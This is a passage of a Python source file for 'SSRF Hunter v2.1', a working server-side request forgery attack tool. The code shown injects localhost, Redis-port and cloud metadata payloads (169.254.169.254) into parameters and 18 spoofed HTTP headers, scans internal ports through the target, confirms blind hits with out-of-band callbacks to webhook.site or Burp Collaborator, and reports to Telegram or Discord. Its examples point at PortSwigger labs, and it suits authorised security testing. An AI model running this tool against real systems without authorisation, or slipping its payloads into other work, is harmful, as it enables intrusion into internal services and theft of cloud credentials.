        def test_port(port):
            payload = f"http://{host}:{port}"
            resp, elapsed = self._inject(base_url, param, payload, method)
            # Open: responds before closed_time threshold AND has some content
            is_open = (resp is not None and
                       (elapsed < closed_time * 0.65 or resp.status_code not in [400, 0]))
            return port, is_open, elapsed, resp

        with ThreadPoolExecutor(max_workers=self.threads) as pool:
            futs = {pool.submit(test_port, p): p for p in INTERNAL_PORTS}
            for fut in as_completed(futs):
                port, is_open, elapsed, resp = fut.result()
                if is_open:
                    sensitive = self._find_sensitive(resp.text if resp else "")
                    log("SUCCESS", f"Port {port} open on {host} (t={elapsed:.2f}s)")
                    finding = {
                        "phase":5, "name":"open_port", "type":"internal_port",
                        "target_url":base_url, "parameter":param, "host":host, "port":port,
                        "payload":f"http://{host}:{port}",
                        "http_status":resp.status_code if resp else None,
                        "response_preview":resp.text[:200] if resp else "",
                        "sensitive_data":sensitive, "elapsed":elapsed, "severity":"high",
                    }
                    findings.append(finding)
                    self._record(finding)

        return findings

    # ══════════════════════════════════════════════════════════
    # PHASE 6 (OPT-IN) — Header injection
    # ══════════════════════════════════════════════════════════

    # Headers that are sometimes used as SSRF vectors
    SSRF_HEADERS = [
        "X-Forwarded-For",
        "X-Forwarded-Host",
        "X-Real-IP",
        "X-Original-URL",
        "X-Rewrite-URL",
        "X-Custom-IP-Authorization",
        "X-Host",
        "X-HTTP-Host-Override",
        "Forwarded",
        "Referer",
        "Origin",
        "True-Client-IP",
        "CF-Connecting-IP",
        "Client-IP",
        "X-Remote-IP",
        "X-Remote-Addr",
        "X-ProxyUser-Ip",
        "X-Original-Host",
    ]

    def phase_headers(self, base_url, method):
        """
        Inject SSRF payloads into HTTP headers instead of body/query params.
        Only runs when --test-headers is passed.
        """
        log("PHASE", f"[6-OPT] Header injection — {bold(base_url[:50])}")

        # Baseline: no injected headers
        base_resp, base_time = self._req(base_url, method)
        if base_resp is None:
            log("WARN", "Header phase: baseline request failed")
            return []

        findings = []
        # Test 3 payloads per header to keep it fast
        test_payloads = [
            "http://127.0.0.1",
            "http://169.254.169.254/latest/meta-data/",
            self.oob.url("hdr") if self.oob.mode != "none" else "http://127.0.0.1:6379",
        ]

        for header in self.SSRF_HEADERS:
            for payload in [p for p in test_payloads if p]:
                resp, elapsed = self._req(base_url, method,
                                          extra_headers={header: payload})
                if resp is None:
                    continue

                is_finding, reasons, confidence = self._diff(
                    base_resp, resp, base_time, elapsed)
                sensitive = self._find_sensitive(resp.text)
                if sensitive:
                    is_finding = True
                    confidence = max(confidence, 90)

                real_reasons = [r for r in reasons
                                if not r.startswith(("validation_present","noise_hint:"))]
                if not is_finding or not real_reasons:
                    continue

                severity = ("critical" if sensitive or confidence >= 85 else
                            "high"     if confidence >= 65 else "medium")
                finding = {
                    "phase": 6, "name": "header_ssrf", "type": "header_injection",
                    "target_url": base_url, "parameter": f"[header] {header}",
                    "payload": payload, "http_status": resp.status_code,
                    "response_size": len(resp.text), "diff_reasons": real_reasons,
                    "sensitive_data": sensitive, "elapsed": elapsed,
                    "severity": severity, "confidence": confidence,
                    "evidence": {
                        "raw_request":  getattr(resp, "_raw_request", ""),
                        "raw_response": self._format_raw_response(resp),
                        "http_status":  resp.status_code,
                    },
                }
                log("FOUND", f"Header SSRF! {header}: {payload}")
                self._print_evidence(finding)
                findings.append(finding)
                self._record(finding)

                time.sleep(0.05)

        if not findings:
            log("DEBUG", f"Headers phase: no findings ({len(self.SSRF_HEADERS)} headers × {len(test_payloads)} payloads)")
        return findings

    # ══════════════════════════════════════════════════════════
    # ORCHESTRATOR
    # ══════════════════════════════════════════════════════════

    def test_param(self, base_url, param, method="GET", deep=False,
                   skip_protocols=False, custom_payloads=None,
                   test_headers=False):
        log("INFO", f"{'─'*56}")
        log("INFO", f"Testing {bold(cyan(param))} | method={method} | {base_url[:55]}")

        summary = {
            "target_url":base_url, "parameter":param, "method":method,
            "timestamp":datetime.now().isoformat(),
            "phases_run":[], "findings":[], "is_vulnerable":False, "severity":"none",
        }

        # ── Phase 1: OOB fire (non-blocking — poll happens at the end) ──
        p1 = self.phase_oob(base_url, param, method)
        summary["phases_run"].append("oob")
        oob_tag = p1.get("tag")   # we'll poll this after all phases

        # ── Phase 2: Localhost bypass ────────────────────────────────────
        p2 = self.phase_localhost(base_url, param, method, custom_payloads)
        summary["phases_run"].append("localhost")
        summary["findings"].extend(p2)

        # ── Phase 3: Cloud metadata ──────────────────────────────────────
        p3 = self.phase_cloud(base_url, param, method)
        summary["phases_run"].append("cloud")
        summary["findings"].extend(p3)

        # ── Phase 4: Alt protocols ───────────────────────────────────────
        if not skip_protocols:
            p4 = self.phase_protocols(base_url, param, method)
            summary["phases_run"].append("protocols")
            summary["findings"].extend(p4)

        # ── Phase 5: Port scan (--deep only) ─────────────────────────────
        if deep:
            p5 = self.phase_portscan(base_url, param, method)
            summary["phases_run"].append("portscan")
            summary["findings"].extend(p5)

        # ── Phase 1 poll: NOW check OOB after all phases ran ─────────────
        # All other phases took real time — OOB callback may have arrived by now
        if oob_tag and self.oob.mode != "none":
            log("OOB", f"Polling OOB callbacks for tag={oob_tag}…")
            interactions = self.oob.check(oob_tag, wait=self.oob.wait)
            if interactions:
                p1.update({
                    "oob_received": True,
                    "interactions": len(interactions),
                    "status": "confirmed",
                })
                log("OOB", f"✅ OOB CONFIRMED — {len(interactions)} callback(s)!")
                finding = {
                    **p1, "type":"blind_ssrf",
                    "target_url":base_url, "severity":"high",
                    "confidence": 85,
                }
                summary["findings"].append(finding)
                self._record(finding)
            else:
                log("DEBUG", "No OOB callback received")

        summary["oob_received"] = p1.get("oob_received", False)

        # ── Summarize ────────────────────────────────────────────────────
        if summary["findings"]:
            summary["is_vulnerable"] = True
            sevs = [f.get("severity","medium") for f in summary["findings"]]
            summary["severity"] = ("critical" if "critical" in sevs else
                                   "high"     if "high"     in sevs else "medium")
            log("FOUND", f"{param}: {len(summary['findings'])} finding(s) — {bold(red(summary['severity']))}")
        else:
            log("DEBUG", f"{param}: no findings")

        return summary

# ══════════════════════════════════════════════════════════════
#  REPORTER
# ══════════════════════════════════════════════════════════════

class Reporter:
    def __init__(self, out_file):
        self.out_file = out_file
        self.started  = datetime.now()
        self.data = {
            "tool":"SSRF Hunter v2.1", "generated":self.started.isoformat(),
            "scan_config":{}, "targets":[], "findings":[],
            "summary":{
                "total_targets":0,"total_params":0,"vulnerable_params":0,
                "severity_counts":{"critical":0,"high":0,"medium":0},
                "finding_types":{},
            },
        }

    def set_config(self, cfg):
        self.data["scan_config"] = cfg

    def add(self, target, param_summaries):
        self.data["summary"]["total_targets"] += 1
        self.data["targets"].append({"url":target,"params":param_summaries,
                                      "timestamp":datetime.now().isoformat()})
        for ps in param_summaries:
            self.data["summary"]["total_params"] += 1
            if ps.get("is_vulnerable"):
                self.data["summary"]["vulnerable_params"] += 1
                sev = ps.get("severity","medium")
                self.data["summary"]["severity_counts"][sev] = \
                    self.data["summary"]["severity_counts"].get(sev,0)+1
            for f in ps.get("findings",[]):
                self.data["findings"].append({"target":target,**f})
                ft = f.get("name","unknown")
                self.data["summary"]["finding_types"][ft] = \
                    self.data["summary"]["finding_types"].get(ft,0)+1

    def save(self):
        self.data["duration_seconds"] = round((datetime.now()-self.started).total_seconds(),1)
        Path(self.out_file).parent.mkdir(parents=True, exist_ok=True)
        with open(self.out_file,"w",encoding="utf-8") as fh:
            json.dump(self.data, fh, indent=2, default=str)
        log("SUCCESS", f"Report → {bold(cyan(self.out_file))}")
        return self.out_file

    def print_summary(self):
        s  = self.data["summary"]
        sc = s["severity_counts"]
        fn = len(self.data["findings"])
        print(f"\n{'═'*60}")
        print(bold("   📊  SSRF HUNTER v2.1 — RESULTS"))
        print('═'*60)
        print(f"   Targets       : {s['total_targets']}")
        print(f"   Params Tested : {s['total_params']}")
        print(f"   Vulnerable    : {red(bold(str(s['vulnerable_params'])))}")
        print(f"   Critical      : {red(bold(str(sc.get('critical',0))))}")
        print(f"   High          : {yellow(str(sc.get('high',0)))}")
        print(f"   Total Findings: {bold(str(fn))}")
        if fn:
            print(f"\n   {'─'*56}")
            print(f"   {bold('FINDINGS:')}")
            for f in sorted(self.data["findings"],
                            key=lambda x: {"critical":0,"high":1,"medium":2}.get(x.get("severity",""),3))[:20]:
                sev = f.get("severity","?")
                col = red if sev=="critical" else yellow if sev=="high" else cyan
                print(f"   {col(sev[:4].upper())} │ {f.get('parameter','?'):<18} │ {str(f.get('payload','?'))[:45]}")
        print('═'*60)
        print(f"   Report : {cyan(self.out_file)}")
        print('═'*60)

# ══════════════════════════════════════════════════════════════
#  HELPERS
# ══════════════════════════════════════════════════════════════

def detect_params(url, method="GET", session=None, timeout=8):
    """
    Detect parameters to test.
    Priority:
      1. Params already in the URL query string
      2. If POST: sniff body params via a probe request
      3. If still nothing: warn and return empty (no guessing by default)
    """
    parsed = urllib.parse.urlparse(url)
    found  = [k for k, v in urllib.parse.parse_qsl(parsed.query)]

    if found:
        ssrf_likely = [p for p in found if p.lower() in [c.lower() for c in COMMON_PARAMS]]
        rest        = [p for p in found if p not in ssrf_likely]
        log("INFO", f"Params from URL: {found}")
        return ssrf_likely + rest

    # Try to sniff body params for POST endpoints
    if method.upper() in ("POST", "PUT", "PATCH") and session:
        try:
            probe = session.get(url, timeout=timeout, verify=False, allow_redirects=False)
            ct = probe.headers.get("content-type","")
            # Look for form fields in any HTML form on the page
            body_params = re.findall(r'name=["\']([^"\']+)["\']', probe.text)
            if body_params:
                log("INFO", f"Body params sniffed from page: {body_params}")
                ssrf_likely = [p for p in body_params if p.lower() in [c.lower() for c in COMMON_PARAMS]]
                rest        = [p for p in body_params if p not in ssrf_likely]
                return (ssrf_likely + rest) or body_params
        except Exception:
            pass

    # Nothing found
    log("WARN", bold(yellow(
        "No parameters detected in URL. Options:\n"
        "  ► -p param1,param2        specify parameters manually (recommended)\n"
        "  ► -m POST -p stockApi     for POST body injection\n"
        "  ► --guess-params          let tool try common SSRF param names (noisy!)"
    )))
    return []


def normalize_url(raw: str) -> str:
    """
    Clean up common URL problems before scanning:
    - &amp; → &   (HTML entity from copy-paste)
    - strip surrounding quotes if user accidentally included them
    - warn if looks like shell ate the & (too-short URL with no params)
    """
    url = raw.strip().strip("'\"")
    # HTML entity ampersand — common when copying from browser source
    if "&amp;" in url:
        url = url.replace("&amp;", "&")
        log("WARN", f"Auto-fixed &amp; → & in URL")
    return url


def guess_params():
    """Return common SSRF param names for guessing mode."""
    log("WARN", yellow("--guess-params active: results will contain noise. Verify every finding manually."))
    return COMMON_PARAMS[:20]

def check_tools():
    tools = {
        "interactsh-client": ["interactsh-client","-version"],
        "gopherus":          ["python3","gopherus.py","--help"],
        "httpx":             ["httpx","-version"],
        "nuclei":            ["nuclei","-version"],
        "curl":              ["curl","--version"],
    }
    print(bold("\n  External Tools:"))
    for name, cmd in tools.items():
        try:
            r = subprocess.run(cmd, capture_output=True, timeout=4)
            ok = r.returncode in [0,1,2]
        except (FileNotFoundError, subprocess.TimeoutExpired):
            ok = False
        print(f"    {name:<25} {green('✓ installed') if ok else red('✗ not found')}")
    print()

# ══════════════════════════════════════════════════════════════
#  ARGUMENT PARSER
# ══════════════════════════════════════════════════════════════

def build_parser():
    p = argparse.ArgumentParser(
        prog="ssrf_hunter.py",
        description=bold("SSRF Hunter v2.0"),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  EXAMPLES
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  # PortSwigger / GET param:
  python ssrf_hunter.py -u "https://lab.web-security-academy.net/product/stock?stockApi=x"

  # POST form-encoded (most SSRF labs):
  python ssrf_hunter.py -u "https://target.com/stock" -p "stockApi" -m POST

  # POST JSON body:
  python ssrf_hunter.py -u "https://target.com/api" -p "url" -m POST --post-type json

  # File of URLs + custom OOB:
  python ssrf_hunter.py -f urls.txt -d "xyz.burpcollaborator.net"

  # Telegram notifications:
  python ssrf_hunter.py -u "https://target.com" --telegram-token T --telegram-chat C

  # Discord:
  python ssrf_hunter.py -u "https://target.com" --discord "https://discord.com/api/webhooks/..."

  # Deep mode (port scan) — run after you confirm SSRF:
  python ssrf_hunter.py -u "https://target.com?url=x" --deep

  # Custom bypass wordlist:
  python ssrf_hunter.py -u "https://target.com" -p "url" --wordlist bypasses.txt
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
"""
    )
    tg = p.add_argument_group("🎯  Target")
    tg.add_argument("-u","--url")
    tg.add_argument("-f","--file")
    tg.add_argument("-p","--params")
    tg.add_argument("-m","--method", default="GET", choices=["GET","POST","PUT","PATCH"])

    og = p.add_argument_group("📡  OOB")
    og.add_argument("-d","--domain", help="Custom OOB domain. Auto: webhook.site if omitted")
    og.add_argument("--oob-wait", type=int, default=5, metavar="SEC")

    ng = p.add_argument_group("🔔  Notifications")
    ng.add_argument("--telegram-token", metavar="TOKEN")
    ng.add_argument("--telegram-chat",  metavar="CHATID")
    ng.add_argument("--discord",        metavar="URL")

    pg = p.add_argument_group("💣  Payloads")
    pg.add_argument("--wordlist", metavar="FILE", help="Custom bypass payload file")
    pg.add_argument("--post-type", default="auto", choices=["auto","json","form"],
                    help="POST body format: auto (default=form), json, form")
    pg.add_argument("--cookie",  metavar="STRING",
                    help="Session cookies to include (e.g. 'session=abc; csrf=xyz')")
    pg.add_argument("--header",  metavar="HEADER", action="append", dest="headers",
                    help="Extra request header (repeatable): --header 'X-Auth: token'")

    adv = p.add_argument_group("⚡  Advanced")
    adv.add_argument("--deep",         action="store_true",
                     help="[SLOW] Full port scan on 127.0.0.1 — run after confirming SSRF")
    adv.add_argument("--no-protocols", action="store_true",
                     help="Skip file/gopher/dict protocol phase (faster)")
    adv.add_argument("--threads",      type=int, default=5, metavar="N",
                     help="Threads for port scan (default 5, max 20)")
    adv.add_argument("--guess-params", action="store_true",
                     help="[NOISY] Try 20 common SSRF param names when none detected. "
                          "Produces false positives — verify every finding manually.")
    adv.add_argument("--test-headers", action="store_true",
                     help="Also inject SSRF payloads into HTTP headers "
                          "(X-Forwarded-For, Referer, Origin, etc.). "
                          "Runs once per target, independent of -p.")

    gn = p.add_argument_group("⚙️  General")
    gn.add_argument("-o","--output",
                    default=f"ssrf_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json")
    gn.add_argument("-t","--timeout",  type=int, default=10, metavar="SEC")
    gn.add_argument("-v","--verbose",  action="store_true")
    gn.add_argument("--no-color",      action="store_true")
    gn.add_argument("--check-tools",   action="store_true")
    return p

# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════

def main():
    parser = build_parser()
    args   = parser.parse_args()

    global NO_COLOR
    NO_COLOR = args.no_color

    if args.check_tools:
        check_tools(); sys.exit(0)

    if not args.url and not args.file:
        parser.print_help(); sys.exit(1)

    if not NO_COLOR: print(cyan(BANNER))
    else: print("=== SSRF HUNTER v2.1 ===")

    # ── Load + normalize targets ──────────────────────────────
    raw_targets = []
    if args.url:   raw_targets.append(args.url.strip())
    if args.file:
        try:
            lines = Path(args.file).read_text(encoding="utf-8").splitlines()
            raw_targets += [l.strip() for l in lines if l.strip() and not l.startswith("#")]
        except FileNotFoundError:
            log("ERROR", f"File not found: {args.file}"); sys.exit(1)

    if not raw_targets:
        log("ERROR", "No targets loaded"); sys.exit(1)

    targets = []
    for raw in raw_targets:
        clean = normalize_url(raw)
        # Detect shell-ate-the-& problem: URL appears to have only one param
        # but it should have more (common sign: value placeholder like =x or =FUZZ)
        parsed_check = urllib.parse.urlparse(clean)
        qs_check = urllib.parse.parse_qsl(parsed_check.query)
        if len(qs_check) == 1 and qs_check[0][1] in ("x","FUZZ","test","1",""):
            log("WARN", yellow(
                f"URL has only 1 param with placeholder value — "
                f"if you meant a multi-param URL with &, always quote it:\n"
                f"  ✓  python ssrf_hunter.py -u \"{clean}\"\n"
                f"  ✗  python ssrf_hunter.py -u {clean}   ← shell eats &"
            ))
        targets.append(clean)

    log("INFO", f"{len(targets)} target(s) loaded")

    # Custom payloads
    custom_payloads = []
    if args.wordlist:
        try:
            custom_payloads = [l.strip() for l in Path(args.wordlist).read_text().splitlines()
                               if l.strip() and not l.startswith("#")]
            log("INFO", f"Custom wordlist: {len(custom_payloads)} payloads")
        except FileNotFoundError:
            log("WARN", f"Wordlist not found: {args.wordlist}")

    # Setup
    oob      = OOBHandler(domain=args.domain, wait=args.oob_wait)
    notifier = Notifier(args.telegram_token, args.telegram_chat, args.discord)
    tester   = SSRFTester(oob, notifier, timeout=args.timeout,
                          threads=min(max(args.threads,1),20),
                          post_type=args.post_type,
                          cookies=args.cookie,
                          extra_headers=args.headers)
    reporter = Reporter(args.output)
    reporter.set_config({
        "oob_mode":args.oob.mode if hasattr(args,"oob") else oob.mode,
        "oob_domain":oob.oob_domain, "deep":args.deep,
        "no_protocols":args.no_protocols, "method":args.method,
        "post_type":args.post_type, "timeout":args.timeout,
    })

    print(f"\n  {'─'*58}")
    print(f"  OOB       : {cyan(oob.mode)} ({oob.oob_domain or 'none'})")
    print(f"  Notify    : {green('✓') if notifier.enabled else '–'}")
    print(f"  Method    : {args.method}  POST-type: {args.post_type}")
    print(f"  Deep      : {red(bold('YES')) if args.deep else '–'}")
    print(f"  Headers   : {cyan('✓') if args.test_headers else '–'}")
    print(f"  Targets   : {bold(str(len(targets)))}")
    print(f"  Output    : {cyan(args.output)}")
    print(f"  {'─'*58}\n")

    # Scan
    for target in targets:
        log("INFO", f"{'═'*56}")
        log("INFO", f"TARGET: {bold(target)}")
        log("INFO", f"{'═'*56}")

        # ── Reachability probe + method auto-detection ──────────
        # Must run BEFORE detect_params so effective_method is known
        log("INFO", "Probing target reachability…")

        effective_method = args.method
        probe_resp, _ = tester._req(target, effective_method, allow_redirects=True)

        # If GET failed or got 405 → try POST automatically
        if probe_resp is None or probe_resp.status_code == 405:
            if effective_method == "GET":
                log("WARN", yellow("GET returned 405 or failed → probing with POST…"))
                post_probe, _ = tester._req(target, "POST", allow_redirects=True)
                if post_probe is not None and post_probe.status_code != 405:
                    log("SUCCESS", f"Endpoint accepts POST (status={post_probe.status_code})")
                    log("WARN", yellow(
                        f"Auto-switching to POST for this target.\n"
                        f"  Tip: next time use: -m POST -p <param>"
                    ))
                    effective_method = "POST"
                    probe_resp = post_probe
                elif probe_resp is not None and probe_resp.status_code == 405:
                    log("WARN", yellow(
                        f"Endpoint returns 405 for {effective_method} — try specifying the correct method:\n"
                        f"  -m POST  or  -m PUT  or  -m PATCH"
                    ))

        if probe_resp is None:
            log("ERROR", red(
                f"Target unreachable: {target[:80]}\n"
                f"  Try these in order:\n"
                f"  1. curl -sk '{target}' -o /dev/null -w '%{{http_code}}'  ← check manually\n"
                f"  2. --cookie 'session=abc123'   ← if auth required\n"
                f"  3. --header 'Authorization: Bearer TOKEN'\n"
                f"  4. Check network/VPN/proxy settings"
            ))
            reporter.add(target, [])
            continue

        log("SUCCESS", f"Target reachable — method={effective_method} status={probe_resp.status_code} size={len(probe_resp.text)}")

        # ── Determine params to test ────────────────────────
        if args.params:
            params = [p.strip() for p in args.params.split(",") if p.strip()]
            log("INFO", f"Params (manual): {params}")
        elif args.guess_params:
            params = guess_params()
        else:
            params = detect_params(target, method=effective_method,
                                   session=tester.session, timeout=args.timeout)

        # ── Multi-param info ─────────────────────────────────
        if len(params) > 1:
            log("INFO", f"{bold(str(len(params)))} params to test: {params}")
            log("INFO", "Each param tested independently — others preserved in request")

        target_results = []

        # ── Per-param scan ───────────────────────────────────
        if params:
            for param in params:
                result = tester.test_param(
                    base_url=target, param=param, method=effective_method,
                    deep=args.deep, skip_protocols=args.no_protocols,
                    custom_payloads=custom_payloads or None,
                )
                target_results.append(result)
        else:
            log("SKIP", f"No params — skipping param phases (use -p or --guess-params)")

        # ── Header injection phase (per target, not per param) ─
        if args.test_headers:
            log("INFO", f"{'─'*56}")
            log("INFO", f"Running header injection phase…")
            header_findings = tester.phase_headers(target, effective_method)
            # Attach header findings to a synthetic summary
            if header_findings:
                header_summary = {
                    "target_url": target, "parameter": "[headers]",
                    "method": args.method, "phases_run": ["headers"],
                    "findings": header_findings, "is_vulnerable": True,
                    "severity": max(
                        (f.get("severity","medium") for f in header_findings),
                        key=lambda s: {"critical":2,"high":1,"medium":0}.get(s,0)
                    ),
                }
                target_results.append(header_summary)
            else:
                target_results.append({
                    "target_url": target, "parameter": "[headers]",
                    "phases_run": ["headers"], "findings": [],
                    "is_vulnerable": False, "severity": "none",
                })

        reporter.add(target, target_results)

    reporter.save()
    reporter.print_summary()

    if notifier.enabled and reporter.data["findings"]:
        n    = len(reporter.data["findings"])
        crit = reporter.data["summary"]["severity_counts"].get("critical",0)
        notifier.send("Scan Complete",
            f"**{n} findings** | {len(targets)} target(s)\nCritical: {crit}\nReport: `{args.output}`",
            "FOUND" if crit else "INFO")

if __name__ == "__main__":
    main()
